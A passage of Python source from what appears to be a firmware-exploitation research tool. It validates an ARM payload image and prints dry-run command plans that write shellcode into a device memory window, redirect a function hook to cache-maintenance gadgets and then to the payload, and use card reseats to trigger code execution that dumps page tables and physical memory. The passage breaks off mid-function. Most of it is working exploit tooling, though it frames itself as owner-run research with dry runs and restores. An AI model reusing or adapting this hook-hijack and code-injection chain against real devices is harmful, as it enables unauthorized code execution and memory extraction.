        need(len(MR_IMAGE_WORDS) * 4 == MR_IMAGE_LEN, "the mode-4 image length drifted")
        need(MR_IMAGE_LEN == MR4_IMAGE_LEN, "the mode-4 image is not the pinned length")
        need(MR4_ARG0 == 0, "the mode-4 request must carry no host address")
        need(MR4_ARG1 == 0x160 and MR4_ARG1 == MR2_MAXLEN,
             "the mode-4 length is not the fixed first-round read")
        need(MR_DATA_OFF + 4 * MR4_COUNT <= MR_OUT_LEN,
             "the mode-4 capture exceeds the output")
        need(MR_POOL_WORDS == 7, "the mode-4 pool size drifted")
        need(MR_IMAGE_WORDS[15] == 0xE3500004, "the mode-4 mode gate drifted")
        need(MR_IMAGE_WORDS[21] == 0xE3520E16, "the mode-4 length gate drifted")
        need(MR_IMAGE_WORDS[53] == 0xE5832000, "the mode-4 L1[0] map store drifted")
        need(MR_IMAGE_WORDS[57] == 0xEE080F37, "the mode-4 map TLBIMVA drifted")
        need(MR_IMAGE_WORDS[79] == 0xE5832000, "the mode-4 restore store drifted")
    if S1SREAD:
        need(len(MR_IMAGE_WORDS) * 4 == MR_IMAGE_LEN,
             "the sparse-dump image length drifted")
        need(S1S_PAIRS * 8 == MR_OUT_LEN - MR_DATA_OFF,
             "the sparse-dump pair capacity is not the data area")
        need(S1S_TABLE % S1S_TABLE_LEN == 0 and S1S_ENTRIES * 4 == S1S_TABLE_LEN,
             "the L1 table is not the N=1 8-KB table")
        need(MR2_PAGE <= S1S_TABLE
             and S1S_TABLE + S1S_TABLE_LEN <= MR2_PAGE + MR2_PAGE_LEN,
             "the L1 scan is not inside the pre-checked 64-KB page")
    blocks = mr_install_blocks()
    need(len(blocks) == MR_IMAGE_BLOCKS, "the install block count drifted")
    flat = [w for b in blocks for w in b]
    need(flat[:len(MR_IMAGE_WORDS)] == list(MR_IMAGE_WORDS),
         "the install blocks do not start with the image")
    need(flat[len(MR_IMAGE_WORDS):] == [0] * ((MR_IMAGE_SPAN - MR_IMAGE_LEN) // 4),
         "the install padding is not zero")
    pre = mr_prestate_blocks(0, 0, 0)
    need(len(pre) == MR_OUT_BLOCKS, "the output pre-state block count drifted")
    need(mr_prestate_words(0, 0, 0)[MR_COUNTER_OFF // 4] == MR_SEED,
         "the pre-state seed is not at MR_COUNTER_OFF")
    need(mr_request_check(0, 0, 0) == MR_SALT, "the mode-0 checksum drifted")
    need(mr_request_check(1, 0x3F004000, 49) == (1 + 0x3F004000 + 49 + MR_SALT) & 0xFFFFFFFF,
         "the checksum arithmetic drifted")
    # every PC-relative literal load must land in the literal pool; branches in-image
    for i, w in enumerate(MR_IMAGE_WORDS[:len(MR_IMAGE_WORDS) - MR_POOL_WORDS]):
        va = MR_A_VA + 4 * i
        if (w & 0x0F7F0000) == 0x051F0000 and ((w >> 12) & 0xF) != 15:
            target = va + 8 + (w & 0xFFF)
            need(MR_A_VA + MR_IMAGE_LEN - 4 * MR_POOL_WORDS <= target < MR_A_VA + MR_IMAGE_LEN,
                 f"literal load at {va:#x} -> {target:#x} outside the pool")
        if (w >> 25) & 7 == 5 and (w >> 28) & 0xF not in (0xF,):
            off = w & 0xFFFFFF
            if off & 0x800000:
                off -= 1 << 24
            tgt = va + 8 + 4 * off
            need(MR_A_VA <= tgt < MR_A_VA + MR_IMAGE_SPAN,
                 f"branch at {va:#x} -> {tgt:#x} outside the image")
    if L1READ or M2READ or S1SREAD or M4READ or M2WREAD or M4CREAD or M4IREAD or M2SREAD:
        idx = MR_IMAGE_WORDS.index(0x4005B90C) if 0x4005B90C in MR_IMAGE_WORDS else -1
        need(0 <= idx <= len(MR_IMAGE_WORDS) - 5
             and MR_IMAGE_WORDS[idx - 1] == 0xE320F000
             and MR_IMAGE_WORDS[idx - 2] == 0xE59FF000,
             "the tail literal drifted")
    else:
        need(MR_IMAGE_WORDS[len(MR_IMAGE_WORDS) - 2] == 0x4005B90C or
             MR_IMAGE_WORDS[len(MR_IMAGE_WORDS) - 1] == 0,
             "the tail literal drifted")
    need(MR_IMAGE_WORDS.count(0x4005B90C) == 1 and
         MR_IMAGE_WORDS[MR_IMAGE_WORDS.index(0x4005B90C)] & 1 == 0,
         "the tail target is not the A32 installed hook")
    for msg in fails:
        print(f"FAIL: {msg}")
    if fails:
        return 1
    print("memread image checks PASS")
    return 0


def plan() -> int:
    """Print every command of the two-pop payload round; send nothing."""
    print("# T-236 payload round — DRY RUN. No USB access. No device writes.")
    print(f"# slice REC={REC_BASE:#010x}; window write offsets 0x0000..0xFFFF; "
          f"placement off={PLACE_OFF:#06x} VA={PLACE_VA:#010x}")
    print(f"# payload sha256 {PAYLOAD_SHA256}")
    print()
    _emit("STEP", comment="0 baseline reads (stability double-read)")
    _emit("CMD", OP_OPEN, [1], "OpenSession(1)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "baseline: hook block [+0x122A]")
    _emit("CMD", OP_RDWR, [0x121A], "baseline: free head / in-use head [+0x121A]")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "baseline placement read #1 (stability)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "baseline placement read #2 (stability)")
    _emit("CMD", OP_RDWR, [0x3F0], "baseline: COLDDATA tail sum block [+0x3F0]")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "baseline placement read #1 again (separated)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "baseline placement read #2 again (separated)")
    print()
    _emit("STEP", comment="1 write + verify the 32-byte A32 shim")
    b0 = PAYLOAD_WORDS[0:4]
    b1 = PAYLOAD_WORDS[4:8]
    _emit("CMD", OP_RDWR, [0x10000 | PLACE_OFF] + b0,
          f"WRITE payload block A -> {PLACE_VA:#010x} (16 B)")
    _emit("CMD", OP_RDWR, [0x10000 | (PLACE_OFF + 0x10)] + b1,
          f"WRITE payload block B -> {PLACE_VA + 0x10:#010x} (16 B)")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "verify block A (expect the A6 words)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "verify block B / COUNTER seed 0x5A5A0000")
    print()
    _emit("STEP", comment="2 D-clean gadget")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(GADGET_D),
          f"install D gadget {GADGET_D:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = D gadget")
    _emit("PAUSE", comment="OWNER: remove the card (card-OUT unmount) and wait for it to settle")
    _emit("CMD", OP_RDWR, [0x121A], "post-D heads (the free must have happened)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "post-D hook block")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-D placement block A")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-D placement block B / counter untouched")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY, "RESTORE the installed hook family")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card (card-IN mount) and wait")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-mount placement block A (must be unchanged)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-mount placement block B / counter seed")
    print()
    _emit("STEP", comment="3 I-invalidate gadget")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(GADGET_I),
          f"install I gadget {GADGET_I:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = I gadget")
    _emit("PAUSE", comment="OWNER: remove the card (card-OUT unmount) and wait")
    _emit("CMD", OP_RDWR, [0x121A], "post-I heads")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "post-I hook block")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-I placement block A")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-I placement block B / counter seed")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY, "RESTORE the installed hook family")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card and wait")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-mount placement block A (must be unchanged)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-mount placement block B / counter seed")
    print()
    _emit("STEP", comment="4 execute the host payload")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(PLACE_VA),
          f"install the host payload {PLACE_VA:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = host payload")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "freshness: placement block A")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "freshness: placement block B / counter seed")
    _emit("PAUSE", comment="OWNER: remove the card (the payload should run)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x1C], "COUNTER read (+0xA1A; expect 0x5A5A0000 + n)")
    _emit("CMD", OP_RDWR, [0x121A], "post-payload heads (n from the walk pair)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "post-payload hook block")
    _emit("CMD", OP_RDWR, [0x3F0], "post-payload COLDDATA tail sum block")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY,
          "RESTORE the installed hook family BEFORE the reseat")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x1C], "final COUNTER read")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "final hook block")
    _emit("CMD", OP_CLOSE, [], "CloseSession")
    print("# dry run complete — nothing was sent")
    return 0

def plan_merged() -> int:
    """Print the T-241 merged-gadget round (TWO pops); send nothing.

    Distinct from plan(): one pop under 0x40002740 replaces the two pops under
    the referenced 0x40002618/0x40002720 pair, so one owner reseat pair (out/in)
    is removed.  The post-merged-pop head read must differ from the pre-pop
    read: that is the live proof that the merged invocation ran and returned
    >= 0 before the hook is restored.  0x40002740 is unreferenced code; this
    round would be its first-ever call.
    """
    print("# T-241 merged-gadget round (TWO pops) - DRY RUN. No USB access. No device writes.")
    print(f"# slice REC={REC_BASE:#010x}; window write offsets 0x0000..0xFFFF; "
          f"placement off={PLACE_OFF:#06x} VA={PLACE_VA:#010x}")
    print(f"# payload sha256 {PAYLOAD_SHA256}")
    print(f"# merged gadget {MERGED_GADGET:#010x}: DCCSW (clean set/way) + ICIALLU in one call.")
    print("# WARNING: that routine is UNREFERENCED resident code (0 indexed callers, 0 raw")
    print("# B/BL/BLX(imm), no literal, no dispatcher entry).  This round would be its")
    print("# first-ever invocation - see research/disassembly/T-241-merged-gadget-round.md.")
    print()
    _emit("STEP", comment="0 baseline reads (stability double-read)")
    _emit("CMD", OP_OPEN, [1], "OpenSession(1)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "baseline: hook block [+0x122A]")
    _emit("CMD", OP_RDWR, [0x121A], "baseline: free head / in-use head [+0x121A]")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "baseline placement read #1 (stability)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "baseline placement read #2 (stability)")
    _emit("CMD", OP_RDWR, [0x3F0], "baseline: COLDDATA tail sum block [+0x3F0]")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "baseline placement read #1 again (separated)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "baseline placement read #2 again (separated)")
    print()
    _emit("STEP", comment="1 write + verify the 32-byte A32 shim")
    b0 = PAYLOAD_WORDS[0:4]
    b1 = PAYLOAD_WORDS[4:8]
    _emit("CMD", OP_RDWR, [0x10000 | PLACE_OFF] + b0,
          f"WRITE payload block A -> {PLACE_VA:#010x} (16 B)")
    _emit("CMD", OP_RDWR, [0x10000 | (PLACE_OFF + 0x10)] + b1,
          f"WRITE payload block B -> {PLACE_VA + 0x10:#010x} (16 B)")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "verify block A (expect the A6 words)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "verify block B / COUNTER seed 0x5A5A0000")
    print()
    _emit("STEP", comment="2 the merged pop: one invocation does DCCSW + ICIALLU")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(MERGED_GADGET),
          f"install merged gadget {MERGED_GADGET:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = merged gadget")
    _emit("CMD", OP_RDWR, [0x121A], "pre-merged-pop heads (baseline for the must-move check)")
    _emit("PAUSE", comment="OWNER: remove the card (card-OUT unmount); the merged pop runs")
    _emit("CMD", OP_RDWR, [0x121A], "post-merged-pop heads (MUST differ from pre; no free -> abort)")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-merged-pop placement block A (must be the A6 words)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-merged-pop placement block B")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x1C],
          "post-merged-pop COUNTER (must stay seed: the payload has not run)")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY,
          "RESTORE the installed hook family BEFORE the reseat")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card (card-IN mount) and wait for it to settle")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-mount placement block A (must be unchanged)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-mount placement block B / counter seed")
    print()
    _emit("STEP", comment="3 the payload pop under the host shim")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "pre-payload placement block A")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "pre-payload placement block B")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(PLACE_VA),
          f"install the host payload {PLACE_VA:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = host payload")
    _emit("CMD", OP_RDWR, [0x121A], "pre-payload-pop heads")
    _emit("PAUSE", comment="OWNER: remove the card (the payload should run)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x1C], "COUNTER read (+0xA1A; expect 0x5A5A0000 + n)")
    _emit("CMD", OP_RDWR, [0x121A], "post-payload heads (n from the walk pair)")
    _emit("CMD", OP_RDWR, [0x3F0], "post-payload COLDDATA tail sum block")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-payload placement block A (must be unchanged)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-payload placement block B")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY,
          "RESTORE the installed hook family BEFORE the reseat")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card")
    print()
    _emit("STEP", comment="4 final reads")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x1C], "final COUNTER read")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "final hook block")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "final placement block A")
    _emit("CMD", OP_CLOSE, [], "CloseSession")
    print("# dry run complete - nothing was sent")
    return 0


def _plan_emit_writes(prefix: str, base: int, blocks: list[list[int]]) -> None:
    for i, b in enumerate(blocks):
        off = base + 16 * i
        _emit("CMD", OP_RDWR, [0x10000 | off] + list(b),
              f"{prefix} {i:02d} -> {REC_BASE + off:#010x}")


def _plan_emit_reads(prefix: str, base: int, count: int) -> None:
    for i in range(count):
        off = base + 16 * i
        _emit("CMD", OP_RDWR, [off], f"{prefix} {i:02d} [+0x{off:04X}]")


def plan_readout() -> int:
    """Print the T-245 read-out round; send nothing.

    P0 baseline (family, heads, placement AND output-region stability double-reads,
    COLDDATA tail) -> P1 the 18 code + 26 output pre-state writes and their
    read-back verification -> P2 the merged pop under 0x40002740 (the free must
    happen; the counter/MAGIC/slots must NOT move) -> P3 the payload pop under
    0x40E4E900 and the read-back sweep -> P4 final reads.  Abort on the first
    mismatch; the family is restored and verified before every reseat cue.
    """
    print("# T-245 read-out round (menu 2b) - DRY RUN. No USB access. No device writes.")
    print(f"# slice REC={REC_BASE:#010x}; window write offsets 0x0000..0xFFFF; "
          f"nothing below 0x{RECORD_HI:X}")
    print(f"# read-out image {RO_CODE_LEN} B (70 words) sha256 {RO_IMAGE_SHA256}")
    print(f"# code off={RO_A_OFF:#06x} VA={RO_A_VA:#010x}; {RO_CODE_BLOCKS} x 16-B "
          f"install blocks -> off {RO_A_OFF + RO_INSTALL_LEN:#06x}")
    print(f"# output off={RO_OUT_OFF:#06x} VA={RO_OUT_VA:#010x}; {RO_OUT_LEN} B = "
          f"{RO_CAP} x 44-B slots + a 56-B trailer + 8 B pad, "
          f"{RO_OUT_BLOCKS} x 16-B blocks")
    print("# 48 write commands: 18 code + 26 output pre-state + 2 hook installs + 2 restores.")
    print("# Every write is a fixed offset + fixed value and is verified by read-back;")
    print("# abort on the first mismatch; the family is restored BEFORE every reseat cue.")
    print()
    _emit("STEP", comment="0 baseline: family, heads, placement + output stability double-reads, tail")
    _emit("CMD", OP_OPEN, [1], "OpenSession(1)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "baseline: hook block [+0x122A] (must be the family)")
    _emit("CMD", OP_RDWR, [RO_HEADS_OFF], "baseline: free head / in-use head [+0x121A]")
    _emit("CMD", OP_RDWR, [RO_A_OFF], "placement read #1 (stability)")
    _emit("CMD", OP_RDWR, [RO_A_OFF + (RO_CODE_BLOCKS - 1) * 16],
          "placement tail block read #1 (stability)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "separator read: hook block")
    _emit("CMD", OP_RDWR, [RO_A_OFF], "placement read #2 (must equal #1)")
    _emit("CMD", OP_RDWR, [RO_A_OFF + (RO_CODE_BLOCKS - 1) * 16],
          "placement tail block read #2 (must equal #1)")
    _plan_emit_reads("output stability read #1", RO_OUT_OFF, RO_OUT_BLOCKS)
    _emit("CMD", OP_RDWR, [HOOK_OFF], "separator read: hook block")
    _plan_emit_reads("output stability read #2 (must equal #1)", RO_OUT_OFF, RO_OUT_BLOCKS)
    _emit("CMD", OP_RDWR, [RO_TAIL_OFF], "baseline: COLDDATA tail sum block [+0x3F0]")
    print()
    _emit("STEP", comment="1 write + verify the 18 code blocks and the 26 output pre-state blocks")
    _plan_emit_writes("WRITE code block", RO_A_OFF, readout_install_blocks())
    _plan_emit_reads("verify code block", RO_A_OFF, RO_CODE_BLOCKS)
    _plan_emit_writes("WRITE output pre-state block", RO_OUT_OFF, readout_prestate_blocks())
    _plan_emit_reads("verify output block", RO_OUT_OFF, RO_OUT_BLOCKS)
    print()
    _emit("STEP", comment="2 the merged pop: one invocation does DCCSW + ICIALLU; the payload must NOT run")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(MERGED_GADGET),
          f"install merged gadget {MERGED_GADGET:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = merged gadget")
    _emit("CMD", OP_RDWR, [RO_A_OFF], "freshness: code first block")
    _emit("CMD", OP_RDWR, [RO_A_OFF + (RO_CODE_BLOCKS - 1) * 16], "freshness: code last block")
    _emit("CMD", OP_RDWR, [RO_HEADS_OFF], "pre-merged-pop heads (baseline for the must-move check)")
    _emit("PAUSE", comment="OWNER: remove the card (card-OUT unmount); the merged pop runs")
    _emit("CMD", OP_RDWR, [RO_HEADS_OFF], "post-merged-pop heads (MUST differ from pre)")
    _emit("CMD", OP_RDWR, [RO_STATE_OFF],
          "post-merged-pop state: counter/index/last/pad (counter MUST be the seed; index/last 0)")
    _plan_emit_reads("post-merged-pop output (must equal the P1 pre-state)", RO_OUT_OFF, RO_OUT_BLOCKS)
    _plan_emit_reads("post-merged-pop code", RO_A_OFF, RO_CODE_BLOCKS)
    _emit("CMD", OP_RDWR, [HOOK_OFF], "post-merged-pop hook block")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY,
          "RESTORE the installed hook family BEFORE the reseat")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card (card-IN mount) and wait for it to settle")
    _plan_emit_reads("post-mount output (must equal the P1 pre-state)", RO_OUT_OFF, RO_OUT_BLOCKS)
    print()
    _emit("STEP", comment="3 the payload pop under the read-out payload, then the read-back sweep")
    _plan_emit_reads("pre-payload code", RO_A_OFF, RO_CODE_BLOCKS)
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(RO_A_VA),
          f"install the read-out payload {RO_A_VA:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = read-out payload")
    _emit("CMD", OP_RDWR, [RO_A_OFF], "freshness: code first block")
    _emit("CMD", OP_RDWR, [RO_A_OFF + (RO_CODE_BLOCKS - 1) * 16], "freshness: code last block")
    _emit("CMD", OP_RDWR, [RO_HEADS_OFF],
          "pre-payload heads (the trailer's F0/U0 reference: T-245 section 8 check 7)")
    _emit("PAUSE", comment="OWNER: remove the card (the payload runs once per freed node)")
    _emit("CMD", OP_RDWR, [RO_STATE_OFF], "COUNTER/INDEX/LAST/pad read (+0xD86)")
    _plan_emit_reads("post-payload output (the 26-block capture)", RO_OUT_OFF, RO_OUT_BLOCKS)
    _emit("CMD", OP_RDWR, [RO_HEADS_OFF], "post-payload heads")
    _emit("CMD", OP_RDWR, [RO_TAIL_OFF], "post-payload COLDDATA tail sum block")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY,
          "RESTORE the installed hook family BEFORE the reseat")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card")
    _plan_emit_reads("post-mount output (must equal the post-pop capture)", RO_OUT_OFF, RO_OUT_BLOCKS)
    print()
    _emit("STEP", comment="4 final reads and the T-245 section 8 classification")
    _emit("CMD", OP_RDWR, [RO_STATE_OFF],
          "final counter/index/last/pad (must equal the post-pop capture)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "final hook block (must be the family)")
    _emit("CMD", OP_RDWR, [RO_HEADS_OFF], "final heads")
    _emit("CMD", OP_RDWR, [RO_TAIL_OFF], "final COLDDATA tail sum block")
    _emit("CMD", OP_CLOSE, [], "CloseSession")
    print("# dry run complete - nothing was sent")
    return 0


MR_MODE_NAME = {0: "CP15 + CPSR snapshot", 1: "runtime L1 entry dump",
                2: "bounded memory copy", 3: "sparse L1 dump (all non-fault entries)",
                4: "C' one-shot PA-0 read"}


def plan_memread(mode: int, arg0: int, arg1: int) -> int:
    """Print the T-249 memory-read round; send nothing.

    P0 baseline (family, heads, code AND output stability double-reads, tail) ->
    P1 the 27 code + 26 output pre-state writes and their read-back -> P2 the
    merged pop (the free must happen; the counter/result must NOT move) -> P3 the
    payload pop and the 26-block capture -> P4 final reads.  The request block is
    fixed by (mode, arg0, arg1); the payload validates its checksum before any
    read and does work only on its first invocation.
    """
    if mode not in (0, 1, 2) and not (S1SREAD and mode == 3) and not (M4READ and mode == 4):
        print(f"REFUSING: unknown memread mode {mode}")
        return 2
    if (mode not in (0, 1) and not (M2READ and mode == 2)
            and not (S1SREAD and mode == 3) and not (M4READ and mode == 4)):
        print(f"REFUSING: unknown memread mode {mode}")
        return 2
    if M2READ:
        print(f"# T-261 mode-2 bounded-read image: src {arg0:#010x} len {arg1:#010x}; "
              f"the model [{MR2_PAGE:#010x}, {MR2_PAGE + MR2_PAGE_LEN:#010x}); "
              f"L2[0] at {MR2_L2_VA:#010x} must be {MR2_DESC:#010x}")
    if S1SREAD:
        print(f"# T-268 mode-3 sparse L1-dump image: resume index {arg0} of "
              f"{S1S_ENTRIES - 1}; table [{S1S_TABLE:#010x}, "
              f"{S1S_TABLE + S1S_TABLE_LEN:#010x}); {S1S_PAIRS} pairs/round")
    if L1READ:
        print(f"# T-258 mode-1 L1-read image: {len(MR1_SPANS)} spans, {MR1_ARG1} words, "
              f"table VA {MR1_ARG0:#010x}; the spans are image constants (not host words)")
    if M4READ:
        print("# T-289 mode-4 C' one-shot PA-0 read: NO host address; the fixed request")
        print(f"#   is (mode=4, arg0=0, arg1={MR4_ARG1:#x}); the image masks IRQ+FIQ,")
        print("#   re-checks TTBR0 0x3F00404A/TTBCR 0x21/DACR 1 + the 16 x 0x00005615 L2,")
        print("#   refuses if L1[0] != 0, maps L1[0]=0x3F006001 (the reset builder's own")
        print("#   word) with STR -> DCCMVAU -> DSB -> TLBIMVA(0) -> DSB -> ISB, copies")
        print(f"#   [0, {MR4_ARG1:#x}) of PA 0 with a checksum, restores + verifies")
        print("#   L1[0]=0, restores the CPSR, tail-calls; the n=2 second invocation")
        print("#   is a NO-OP (the guard sits before cpsid).")
    pre = mr_prestate_words(mode, arg0, arg1)
    print(f"# T-252 amended memory-read round (mode {mode}: {MR_MODE_NAME[mode]}) - DRY RUN.")
    print(f"# slice REC={REC_BASE:#010x}; nothing below 0x{RECORD_HI:X}; op 0x1027 only.")
    print(f"# image {MR_IMAGE_LEN} B ({len(MR_IMAGE_WORDS)} words) sha256 {MR_IMAGE_SHA256}")
    print(f"# code off={MR_A_OFF:#06x} VA={MR_A_VA:#010x}; {MR_IMAGE_BLOCKS} x 16-B blocks")
    print(f"# output off={MR_OUT_OFF:#06x} VA={MR_OUT_VA:#010x}; {MR_OUT_LEN} B = "
          f"{MR_OUT_BLOCKS} x 16-B blocks; data at +0x{MR_DATA_OFF:X}")
    print(f"# the output ends 0x{0x40E4ECE8 - (MR_OUT_VA + MR_OUT_LEN):X} B below the VFS+0x448 sentinel "
          f"(the FUN_4005c3b4 literal target); the sentinel block is read at P0/P4")
    print(f"# request: mode={mode} arg0={arg0:#010x} arg1={arg1:#010x} "
          f"check={mr_request_check(mode, arg0, arg1):#010x}; counter seed {MR_SEED:#010x}")
    print(f"# {MR_IMAGE_BLOCKS + MR_OUT_BLOCKS + 4} write commands: "
          f"{MR_IMAGE_BLOCKS} code + {MR_OUT_BLOCKS} output + 2 hook installs "
          f"+ 2 restores.")
    print("# Every write is a fixed offset + fixed value, verified by read-back; the")
    print("# hook family is restored and verified BEFORE every reseat cue.")
    print()
    _emit("STEP", comment="0 baseline: family, heads, code + output stability double-reads, tail")
    _emit("CMD", OP_OPEN, [1], "OpenSession(1)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "baseline: hook block [+0x122A] (must be the family)")
    _emit("CMD", OP_RDWR, [RO_HEADS_OFF], "baseline: free head / in-use head [+0x121A]")
    _emit("CMD", OP_RDWR, [MR_A_OFF], "code read #1 (stability)")
    _emit("CMD", OP_RDWR, [MR_A_OFF + 16 * (MR_IMAGE_BLOCKS - 1)],
          "code tail block read #1 (stability)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "separator read: hook block")
    _emit("CMD", OP_RDWR, [MR_A_OFF], "code read #2 (must equal #1)")
    _emit("CMD", OP_RDWR, [MR_A_OFF + 16 * (MR_IMAGE_BLOCKS - 1)],
          "code tail block read #2 (must equal #1)")
    _plan_emit_reads("output stability read #1", MR_OUT_OFF, MR_OUT_BLOCKS)
    _emit("CMD", OP_RDWR, [HOOK_OFF], "separator read: hook block")
    _plan_emit_reads("output stability read #2 (must equal #1)", MR_OUT_OFF, MR_OUT_BLOCKS)
    _emit("CMD", OP_RDWR, [RO_TAIL_OFF], "baseline: COLDDATA tail sum block [+0x3F0]")
    print()
    _emit("STEP", comment="1 write + verify the 27 code blocks and the 26 output pre-state blocks")
    _plan_emit_writes("WRITE code block", MR_A_OFF, mr_install_blocks())
    _plan_emit_reads("verify code block", MR_A_OFF, MR_IMAGE_BLOCKS)
    _plan_emit_writes("WRITE output pre-state block", MR_OUT_OFF,
                      mr_prestate_blocks(mode, arg0, arg1))
    _plan_emit_reads("verify output block", MR_OUT_OFF, MR_OUT_BLOCKS)
    print()
    _emit("STEP", comment="2 the merged pop: one invocation does DCCSW + ICIALLU; the payload must NOT run")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(MERGED_GADGET),
          f"install merged gadget {MERGED_GADGET:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = merged gadget")
    _emit("CMD", OP_RDWR, [MR_A_OFF], "freshness: code first block")
    _emit("CMD", OP_RDWR, [MR_A_OFF + 16 * (MR_IMAGE_BLOCKS - 1)], "freshness: code last block")
    _emit("CMD", OP_RDWR, [RO_HEADS_OFF], "pre-merged-pop heads")
    _emit("PAUSE", comment="OWNER: remove the card (card-OUT unmount); the merged pop runs")
    _emit("CMD", OP_RDWR, [RO_HEADS_OFF], "post-merged-pop heads (MUST differ from pre)")
    _emit("CMD", OP_RDWR, [MR_STATE_OFF],
          "post-merged-pop state: save_r0/save_r1/counter/state (counter MUST be the seed)")
    _plan_emit_reads("post-merged-pop output (must equal the P1 pre-state)", MR_OUT_OFF, MR_OUT_BLOCKS)
    _plan_emit_reads("post-merged-pop code", MR_A_OFF, MR_IMAGE_BLOCKS)
    _emit("CMD", OP_RDWR, [HOOK_OFF], "post-merged-pop hook block")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY,
          "RESTORE the installed hook family BEFORE the reseat")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card (card-IN mount) and wait for it to settle")
    _plan_emit_reads("post-mount output (must equal the P1 pre-state)", MR_OUT_OFF, MR_OUT_BLOCKS)
    print()
    _emit("STEP", comment="3 the payload pop under the memory-read payload, then the 88-block capture")
